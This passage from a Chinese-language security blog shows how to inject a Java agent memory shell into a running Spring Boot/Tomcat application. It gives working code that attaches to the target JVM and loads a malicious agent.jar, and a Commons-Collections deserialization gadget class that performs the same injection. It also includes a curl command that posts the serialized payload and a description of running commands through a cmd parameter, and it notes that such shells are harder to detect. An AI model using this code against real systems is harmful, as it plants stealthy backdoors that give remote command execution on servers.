        // 列出当前有哪些 JVM 进程在运行
      	// 这里的 if 条件根据实际情况进行更改
        if (name.contains("com.spring1.Spring1Application")){
            // 获取对应进程的 pid 号
            java.lang.reflect.Method getId = MyVirtualMachineDescriptor.getDeclaredMethod("id",null);
            java.lang.String id = (java.lang.String) getId.invoke(o,null);
            System.out.println("id >>> " + id);
            java.lang.reflect.Method attach = MyVirtualMachine.getDeclaredMethod("attach",new Class[]{java.lang.String.class});
            java.lang.Object vm = attach.invoke(o,new Object[]{id});
            java.lang.reflect.Method loadAgent = MyVirtualMachine.getDeclaredMethod("loadAgent",new Class[]{java.lang.String.class});
            loadAgent.invoke(vm,new Object[]{path});
            java.lang.reflect.Method detach = MyVirtualMachine.getDeclaredMethod("detach",null);
            detach.invoke(vm,null);
            System.out.println("Agent.jar Inject Success !!");
            break;
        }
    }
} catch (Exception e){
    e.printStackTrace();
}
```

#### 效果实现

将我们的SpringBoot环境启动起来，然后将上述代码运行，输入以下内容，代表内存马已经注入成功

![Agent内存马](./images/08.webp)

通过url将cmd参数传入后，可以看到命令执行成功

这里只是正常方式的注入，而实际环境中的大部分环境只能反序列化注入或者jsp文件注入

![Agent内存马](./images/09.webp)

接下来我们尝试通过CC反序列化进行注入Agent内存马，首先编译下面这个Test类为Test.class

```java
import com.sun.org.apache.xalan.internal.xsltc.DOM;
import com.sun.org.apache.xalan.internal.xsltc.TransletException;
import com.sun.org.apache.xalan.internal.xsltc.runtime.AbstractTranslet;
import com.sun.org.apache.xml.internal.dtm.DTMAxisIterator;
import com.sun.org.apache.xml.internal.serializer.SerializationHandler;

public class Test extends AbstractTranslet {
    static {
        try{
            java.lang.String path = "E:\\Tools\\ysoserial\\agent.jar";
            java.io.File toolsPath = new java.io.File(System.getProperty("java.home").replace("jre","lib") + java.io.File.separator + "tools.jar");
            java.net.URL url = toolsPath.toURI().toURL();
            java.net.URLClassLoader classLoader = new java.net.URLClassLoader(new java.net.URL[]{url});
            Class/*<?>*/ MyVirtualMachine = classLoader.loadClass("com.sun.tools.attach.VirtualMachine");
            Class/*<?>*/ MyVirtualMachineDescriptor = classLoader.loadClass("com.sun.tools.attach.VirtualMachineDescriptor");
            java.lang.reflect.Method listMethod = MyVirtualMachine.getDeclaredMethod("list",null);
            java.util.List/*<Object>*/ list = (java.util.List/*<Object>*/) listMethod.invoke(MyVirtualMachine,null);

            System.out.println("Running JVM list ...");
            for(int i=0;i<list.size();i++){
                Object o = list.get(i);
                java.lang.reflect.Method displayName = MyVirtualMachineDescriptor.getDeclaredMethod("displayName",null);
                java.lang.String name = (java.lang.String) displayName.invoke(o,null);
                // 列出当前有哪些 JVM 进程在运行
                // 这里的 if 条件根据实际情况进行更改
                if (name.contains("com.spring1.Spring1Application")){
                    // 获取对应进程的 pid 号
                    java.lang.reflect.Method getId = MyVirtualMachineDescriptor.getDeclaredMethod("id",null);
                    java.lang.String id = (java.lang.String) getId.invoke(o,null);
                    System.out.println("id >>> " + id);
                    java.lang.reflect.Method attach = MyVirtualMachine.getDeclaredMethod("attach",new Class[]{java.lang.String.class});
                    java.lang.Object vm = attach.invoke(o,new Object[]{id});
                    java.lang.reflect.Method loadAgent = MyVirtualMachine.getDeclaredMethod("loadAgent",new Class[]{java.lang.String.class});
                    loadAgent.invoke(vm,new Object[]{path});
                    java.lang.reflect.Method detach = MyVirtualMachine.getDeclaredMethod("detach",null);
                    detach.invoke(vm,null);
                    System.out.println("Agent.jar Inject Success !!");
                    break;
                }
            }
        } catch (Exception e){
            e.printStackTrace();
        }
    }

    @Override
    public void transform(DOM document, SerializationHandler[] handlers) throws TransletException {

    }

    @Override
    public void transform(DOM document, DTMAxisIterator iterator, SerializationHandler handler) throws TransletException {

    }

    public Test(){

    }
}
```

使用最近新学习的JavaChains工具进行生成payload，这里使用CC3.2.1动态加载字节码的方式将Agent内存马注入

![Agent内存马](./images/10.webp)

将我们编译生成的Test.class文件上传上去

![Agent内存马](./images/11.webp)

然后生成并下载Payload

![Agent内存马](./images/12.webp)

然后使用curl语句将序列化数据打过去

```java
curl -v "http://localhost:8080/cc" --data-binary "@./test.ser"
```

我们可以看到输入了 【注入成功】，说明我们的Agent内存马已经成功注入

![Agent内存马](./images/13.webp)

传入cmd参数后，可以看到成功的执行了命令

但是由于doFilter不只会执行一次，而是执行多次

![Agent内存马](./images/14.webp)

## 小结

agent内存马的实现形式也是在打Tomcat内存马。他的实现是通过遍历所有的JVM进程，然后向 进程中注入对应的Agent类。

### 比较

agent内存马与filter内存马相比，会多一步将我们的agent.jar上传到目标上，利用代码将agent.jar进行注入，注入后就可以删除agent.jar

agent内存马相比于filter这些内存马更难查杀

### 问题

跟着师傅门的文章看，有些情况下注入agent内存马后网站会崩掉，可能的原因是虚拟内存不足

另一个方面的话就是在关键类寻找不对等的情况下，也会将网站打崩

[# memShell](/tags/memShell/)

[更新一篇
**Spring内存马**](/2025/08/06/Spring%E5%86%85%E5%AD%98%E9%A9%AC/)
[更早一篇
**Groovy脚本执行**](/2025/08/04/Groovy%E8%84%9A%E6%9C%AC%E6%89%A7%E8%A1%8C/)
